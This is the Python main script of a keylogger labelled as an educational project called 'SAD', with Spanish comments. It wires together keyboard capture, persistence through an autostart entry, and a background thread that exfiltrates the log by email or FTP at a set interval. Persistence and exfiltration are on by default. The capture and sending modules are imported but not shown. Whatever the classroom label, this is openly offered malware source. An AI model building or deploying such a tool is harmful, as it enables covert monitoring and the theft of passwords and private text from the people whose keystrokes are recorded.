#!/usr/bin/env python3
"""
Keylogger educativo - Proyecto SAD
Herramienta de ciberseguridad para demostrar técnicas de captura de teclado,
exfiltración de datos y persistencia en sistemas Windows/Linux.

Uso:
    python main.py [opciones]

Opciones:
    --no-persistencia   No añadir entrada de inicio automático
    --no-envio          No iniciar el hilo de exfiltración
    --intervalo N       Segundos entre envíos (por defecto: 60)
    --ayuda             Mostrar esta ayuda
"""

import argparse
import sys
import os

# Añade la carpeta raíz al path para importar el paquete
sys.path.insert(0, os.path.dirname(__file__))

from keylogger_pkg.persistencia import agregar_persistencia
from keylogger_pkg.exfiltracion import iniciar_hilo_envio
from keylogger_pkg.captura import iniciar_captura
import keylogger_pkg.config as config


def parse_args():
    parser = argparse.ArgumentParser(
        description='Keylogger educativo - demostración de técnicas de ciberseguridad',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__
    )
    parser.add_argument('--no-persistencia', action='store_true',
                        help='No registrar inicio automático')
    parser.add_argument('--no-envio', action='store_true',
                        help='No iniciar exfiltración periódica')
    parser.add_argument('--intervalo', type=int, default=config.SEND_INTERVAL,
                        help=f'Segundos entre envíos (defecto: {config.SEND_INTERVAL})')
    return parser.parse_args()


def main():
    args = parse_args()

    print("=" * 50)
    print("  Keylogger educativo - SAD")
    print("=" * 50)
    print(f"  Log:       {config.LOG_FILE}")
    print(f"  Intervalo: {args.intervalo}s")
    print(f"  Email:     {'activado' if config.EMAIL_ENABLED else 'desactivado'}")
    print(f"  FTP:       {'activado' if config.FTP_ENABLED else 'desactivado'}")
    print("=" * 50)

    # Actualiza el intervalo si se pasó por argumento
    config.SEND_INTERVAL = args.intervalo

    if not args.no_persistencia:
        agregar_persistencia()

    if not args.no_envio:
        iniciar_hilo_envio()
        print("[*] Hilo de exfiltración iniciado")

    print("[*] Capturando teclado... (Ctrl+C para detener)\n")
    try:
        iniciar_captura()
    except KeyboardInterrupt:
        print("\n[*] Detenido por el usuario")
        sys.exit(0)


if __name__ == "__main__":
    main()
